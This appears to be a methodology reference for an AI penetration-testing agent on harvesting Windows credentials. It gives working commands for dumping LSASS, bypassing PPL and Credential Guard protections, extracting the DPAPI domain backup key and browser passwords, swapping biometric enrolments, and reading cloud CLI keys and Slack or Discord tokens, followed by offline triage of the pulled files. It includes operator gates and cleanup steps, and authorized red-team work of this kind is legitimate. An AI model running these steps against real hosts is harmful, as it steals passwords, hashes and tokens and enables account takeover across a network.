# Windows Credential Stores — Harvesting & Offline Artifact Triage

The Windows credential stores: LSASS, DPAPI / browsers / Credential Manager / vault, cloud CLI, KeePass, app tokens, and offline triage of pulled artifacts with the installed tool for each format. Read stores before cracking; offline cracking runs only through the operator gate `gate_request(kind="crack", target=, tried=, next_step=)`. Harvested material is handled per `skill_load('internal-methodology')`.

## Credential Harvesting

Elevated credential extraction for lateral movement. These techniques
require admin or SYSTEM — if you're not there yet, see
`references/windows-privesc.md`.

### LSASS Memory Dump

**Check protection first** — on modern hosts the tools below fail or come back empty:
`reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL` (PPL) and Credential Guard via `HKLM\SYSTEM\CurrentControlSet\Control\Lsa!LsaCfgFlags` or `Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard Win32_DeviceGuard | Select SecurityServicesRunning` (1 = Credential Guard running).
PPL makes procdump/comsvcs fail with access denied even for admins. One user-mode bypass
class brings an older, signed, vulnerable system DLL into LSASS (a registered Key Storage
Provider, the WinSock2 `AutodialDLL` value) and exploits it there: admin/SYSTEM, registry
and service changes, noisy — a `state-change` last resort with an operator-provisioned
tool, else hand back.
Credential Guard moves NTLM hashes, TGTs and LSA secrets into isolated `LSAIso.exe`, so
an LSASS dump may not contain domain secrets. Opening LSASS at all needs admin +
`SeDebugPrivilege` (`whoami /priv`). NetExec wraps the modern paths:
`nxc smb <host> -u $USER -p $PASS -M lsassy` / `-M nanodump` / `-M handlekatz`.
When the dump is blocked, fall back to what your rights actually allow (DCSync with
the replication rights, Kerberos ticket triage, SAM/SYSTEM offline for local
secrets) — the full modern playbook is
`skill_ref('ad-methodology', 'credential-access-dpapi-lsass')` § LSASS on modern Windows (PPL / Credential Guard).

### PPL bypass for administrators

**Assumption:** an administrator cannot run code at the protection level of LSASS or the EDR.
**Signal:** you are administrator or SYSTEM, `RunAsPPL` is set, a dump answers access denied, and Credential Guard is off.
**Where:** the Service Control Manager starts a service as PPL when its key holds `LaunchProtected` (`2` Windows light, `3` antimalware light); an administrator can write that key.
**Test:** read-only: `Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | Get-ItemProperty -ErrorAction SilentlyContinue | Where-Object LaunchProtected | Select-Object PSChildName,LaunchProtected,ObjectName,ImagePath`. Two routes follow, both `state-change`, loud, and tried on an owned VM of the same build first (tool: [PPLhost](https://github.com/PaloAltoNetworks/Unit42-Threat-Intelligence-Article-Information/tree/main/PPLhost), operator-provisioned):
- a Microsoft-signed service DLL of an older build with a known code-execution bug: install its catalog file, then set `ServiceDll`, `LaunchProtected`, `ObjectName` and `RequiredPrivileges`, and restart the service. The exploit must run shellcode: a PPL process loads no unsigned DLL;
- an older signed `svchost.exe` as `ImagePath`, with `ServiceMain` naming an export of a signed DLL that writes a process dump. The current `svchost.exe` refuses a custom `ServiceMain` when it runs as PPL.

Before either, `reg export` the service key. Afterwards import it, remove the added values, DLL, catalog, `svchost.exe` and dump, restart the service and read the key back.
**Proof:** the dump of LSASS parses (`pypykatz`). For an EDR process, a canary running as PPL is enough: stop no sensor.
**Not it:** a dump without domain secrets is Credential Guard; a restart that works with no code run is configuration only.
**Siblings:** a kernel read through a signed driver, and a component downgrade: `references/windows-evasion-policy.md`.

### Credential Guard with WDigest re-enabled

**Assumption:** with Credential Guard on, LSASS never holds a plaintext password.
**Signal:** `SecurityServicesRunning` contains `1` (Credential Guard) but not `2` (HVCI), and `RunAsPPL` is off.
**Where:** two variables of `wdigest.dll` inside LSASS; administrator with `SeDebugPrivilege`.
**Test:** read-only: `Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard Win32_DeviceGuard | Select-Object SecurityServicesRunning`, `reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL`. Then `state-change`: read the offsets of `wdigest!g_fParameter_UseLogonCredential` and `wdigest!g_IsCredGuardEnabled` from the symbols of the host's own `wdigest.dll`, note both values, write `1` and `0`, and have a test account log on. A wrong offset crashes LSASS and reboots the host: try it on an owned VM of the same build. Write the two values back afterwards.
**Proof:** the test account's password in LSASS, for a logon made after the write.
**Not it:** sessions opened before the write; a refused handle, which is PPL. With HVCI on, test on the owned VM before relying on it.
**Siblings:** Kerberos service tickets stay in LSASS under Credential Guard: export them (`skill_ref('ad-methodology', 'credential-access-dpapi-lsass')`).

### Remote Credential Guard sessions answer a spoofed server

Credential Guard does not keep the logon credential from being *used* by the protected
process: Remote Credential Guard lets a remote RDP server ask the client's LSA for NTLM
responses and service tickets, and a local program can play both ends of that exchange.
Signal: `Win32_DeviceGuard.SecurityServicesRunning` contains `1`, or administrators reach
a server you hold over RDP with RCG. Tool: [DumpGuard](https://github.com/bytewreck/DumpGuard),
a Windows binary that is not in the pod or the tool manifest (operator-provisioned, else
hand back; read its README for the build you are given):

```cmd
DumpGuard.exe /command:ntlmv1 /target:self /domain:<DOMAIN> /username:<SPN-ACCOUNT> /password:<PASS> [/spn:<SPN>]
```

`/command:` is `ntlmv1`, `ntlmv2`, `kerbtgs` (with `/tgsspn:<service/host>`) or `msv10`;
`/target:` is `self` or `all`. Rights: `self` needs no privilege, only the credentials of
any account that carries an SPN (a machine account does; creating one or setting an SPN
is a `state-change`); `all` needs SYSTEM or an administrator with `SeImpersonatePrivilege`
and reads other people's sessions; `msv10` needs SYSTEM and no SPN account, and covers
local sessions only where Credential Guard is off, plus users who came in over RCG.
Proof: an NTLMv1 response to the fixed challenge `1122334455667788` (it reduces to the NT
hash: that lookup is the `crack` gate, and a third-party lookup service is the operator's
decision), an NTLMv2 response, or a service ticket that authenticates. Not it: a session
listing alone; and the method works with Credential Guard off too, so a response does
not show that Credential Guard is on.

Extract credentials from the LSASS process without Meterpreter:
```cmd
:: procdump (Sysinternals) — most reliable
procdump.exe -accepteula -ma lsass.exe lsass.dmp

:: comsvcs.dll MiniDump — no external tool needed, uses a built-in DLL
:: First get the LSASS PID
tasklist /fi "imagename eq lsass.exe"
:: Then dump (must run from a SYSTEM-context cmd, e.g. via PsExec -s)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Windows\Temp\lsass.dmp full
```

Parse the dump offline:

```bash
# pypykatz — pure Python mimikatz, parses LSASS minidumps directly
pypykatz lsa minidump lsass.dmp
```

### TPM-bound PRT and device keys

**Assumption:** Entra device keys and the PRT session key always live in a TPM.
**Signal:** `dsregcmd /status` shows `AzureAdJoined : YES` with `TpmProtected : NO`, or a `KeyProvider` that is the software provider.
**Where:** Entra-joined virtual machines, servers and older clients; administrator or SYSTEM. Without a TPM the device key is under `C:\ProgramData\Microsoft\Crypto\Keys`, the transport key under `C:\ProgramData\Microsoft\Crypto\SystemKeys`; with one, both are `.PCPKEY` files under a `Crypto\PCPKSP` directory. The PRT cache is `C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Windows\CloudAPCache\AzureAD\<user cache>\Cache\CacheData`.
**Test:** read-only: `dsregcmd /status` in the user's session, and `Get-Tpm`. Taking the keys and the PRT acts as that user and device: a test account, or `cred-use`. Commands: `skill_ref('cloud-azure-methodology', 'endpoint-tokens-prt')`.
**Proof:** a token minted on another machine with the copied material.
**Not it:** a copied `.PCPKEY`: it is unusable without that TPM. On such a host ask Windows for the cookie from the user's session instead, same reference. The certificate in `Cert:\LocalMachine\My` is the public half.

### Windows Hello biometric template store

**Assumption:** a face or fingerprint enrolment can only be changed by the person it belongs to.
**Signal:** administrator on a host where several people, or an administrator, enrolled a biometric, and `Get-Process BioIso` finds nothing. That suggests Enhanced Sign-in Security is off: confirm it on the owned host first.
**Where:** the Windows Biometric Service (`WbioSrvc`). Its database path is the `FilePath` value under `HKLM\SYSTEM\CurrentControlSet\Services\WbioSrvc\Databases\<GUID>`. Each record holds a SID and a template; the key to the templates is in a header sealed with SYSTEM's DPAPI and no other secret.
**Test:** read-only: `Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard Win32_DeviceGuard`, the `Databases` keys, and the ACL of each file. Changing a record signs you in as someone else: `state-change` with two test accounts on an owned host. Stop the service, copy the database, exchange the SIDs of the two records and recompute the header's hash, start the service.
**Proof:** your finger or face opens the other test account's session. Put the saved database back and sign in once with each account.
**Not it:** a sign-in with the PIN; an administrator resetting a password; a match refused because the sensor keeps the templates itself.
**Siblings:** the Hello key used from the user's own session: `skill_ref('cloud-azure-methodology', 'endpoint-tokens-prt')`; the responses of passkey sign-ins, readable without administrator rights in a Windows 11 event log: `skill_ref('web-auth', 'passkeys-webauthn')` § "A passkey login response".

### DPAPI — Browser, Credential Manager & Vault

Chrome, Edge, and Brave seal saved passwords and cookies with a key in `Local State`
that DPAPI wraps under the user's login credential (`os_crypt.encrypted_key`; blobs
prefixed `v10`). Chrome 127 and later on Windows add App-Bound Encryption
(`os_crypt.app_bound_encrypted_key`; blobs prefixed `v20`), for cookies first and other
secrets as they are migrated: read the prefix of each blob rather than assume. The
app-bound key is wrapped under SYSTEM's DPAPI and then the user's and tied to the machine
and the browser's elevation service, so `dpapi::chrome` with the user's key alone, or on
a copied profile, fails. That error is not a dead end: per
Google
it takes SYSTEM on that host or code inside the browser process (injection is a
`state-change`), and the unwrap steps differ by browser and build, so treat a tool's
"decrypted" as unproven until one value checks out.
With SYSTEM access to a DPAPI-only profile, decrypt the user's stored secrets —
browsers, Credential Manager, the vault:

```powershell
# Locate the credential stores
dir C:\Users\*\AppData\Local\Google\Chrome\User Data\Default\Login Data
dir C:\Users\*\AppData\Local\Microsoft\Edge\User Data\Default\Login Data

# Master Key location (needed for offline decryption)
dir C:\Users\*\AppData\Roaming\Microsoft\Protect\*
```

Use `mimikatz` or `SharpDPAPI` to decrypt:

```
# mimikatz — decrypt all DPAPI credential blobs for a user
mimikatz# dpapi::chrome /in:"C:\Users\target\AppData\Local\Google\Chrome\User Data\Default\Login Data" /unprotect

# SharpDPAPI — triage all users' DPAPI secrets
SharpDPAPI.exe triage

# Domain backup key first (needs admin/SYSTEM on a DC): the key that unlocks every
# domain user's masterkey — full workflow: skill_ref('ad-methodology','credential-access-dpapi-lsass') § DPAPI domain backup key
mimikatz# lsadump::backupkey /export                    # on the DC (live): writes ntds_capi_*.pfx/.pvk
SharpDPAPI.exe backupkey /target:dc.domain.local                           # or donpapi/dploot from Linux
dpapi.py backupkeys -t $DOMAIN/$USER:$PASS@$DC --export   # impacket: MS-BKRP domain backup key -> .pvk (DA-equivalent; secretsdump -just-dc does NOT export it)

# With the backup key, decrypt masterkeys + blobs offline (vault, Credential Manager, Wi-Fi, RDCMan):
SharpDPAPI.exe triage /backupkey:<hex>
donpapi collect -d "$DOMAIN" -u "$USER" -p "$PASS" -t $TARGET --pvkfile <domain_backupkey.pvk>   # from the pod; logs in to $TARGET as admin
dpapi.py masterkey -file <masterkey-file> -sid <user-sid> -pvk <domain_backupkey.pvk>   # impacket
```

### Cloud CLI Credentials

```cmd
:: AWS
type %USERPROFILE%\.aws\credentials
type %USERPROFILE%\.aws\config

:: Azure
dir %USERPROFILE%\.azure\
type %USERPROFILE%\.azure\accessTokens.json
type %USERPROFILE%\.azure\azureProfile.json

:: GCP
dir %APPDATA%\gcloud\
type %APPDATA%\gcloud\credentials.db
type %APPDATA%\gcloud\access_tokens.db
```

### KeePass

```cmd
:: Find KeePass database files
dir /s /b *.kdbx

:: Check for KeePass process (memory dump for CVE-2023-32784 on versions < 2.54)
tasklist /fi "imagename eq KeePass.exe"
```

### LaZagne

Cross-platform credential harvester — dumps passwords from browsers,
mail clients, databases, Wi-Fi, sysadmin tools, and more:

```cmd
lazagne.exe all
```

### Application Tokens and Sessions

```cmd
:: Slack tokens
dir /s /b %APPDATA%\Slack\storage\*
type %APPDATA%\Slack\Local Storage\leveldb\*.log

:: Discord tokens
dir /s /b %APPDATA%\discord\Local Storage\leveldb\*

:: Firefox session cookies
dir /s /b %APPDATA%\Mozilla\Firefox\Profiles\*\cookies.sqlite
```

## Offline Artifact Triage

Once you've **pulled a file back** to the container — a registry hive, an event-log
`.evtx`, a packet capture, a DPAPI blob, a saved-credential DB — analyse it with the
installed tool for that format. **Do not write a Python parser for a binary format an
installed tool already reads** (`rules/core.md` §5). The file being on local disk
rather than a live host changes nothing about which tool is correct. Run `command -v <tool>`
first; if the obvious tool is genuinely absent, that's a stop-and-note, not a cue to
reimplement it.

| Artifact you exfiltrated | Drive this — don't reimplement | Notes |
|---|---|---|
| Windows event logs (`*.evtx`) | `chainsaw hunt`/`chainsaw search`, or `evtx_dump` to dump records | chainsaw applies Sigma rules and structures the hunt; `evtx_dump <f>.evtx` gives raw JSON/XML for grep. Never parse the EVTX binary format by hand. |
| Registry hives (`SYSTEM`/`SECURITY`/`SAM`, `NTUSER.DAT`) | `secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL`; `pypykatz registry` | Extracts local hashes, cached domain creds, LSA secrets offline. |
| LSASS dump (`lsass.dmp`) | `pypykatz lsa minidump lsass.dmp` | Parses the minidump offline — no live mimikatz needed. |
| DPAPI blobs / masterkeys | `dpapi.py` (impacket), `pypykatz dpapi` | For browser/credential-store secrets pulled with their masterkey. |
| Packet capture (`.pcap`/`.pcapng`) | `tshark -r cap.pcap …`, `ngrep` | Filter/extract with display filters, not a custom scapy loop. |
| Recovered hashes | none in the worker: `gate_request(kind="crack", target=, tried=, next_step=)` | The operator runs `hashcat`/`john` with the right mode; never a hand-rolled cracking loop. |
| Browser saved-credential DB (`Login Data`, `logins.json`) | `LaZagne`, or the DPAPI path above | See § DPAPI — Browser, Credential Manager & Vault above for the live-host variant. |

If a format genuinely has no installed tool, *then* custom code is justified — and say so in
your summary, naming the candidate tool(s) you checked.
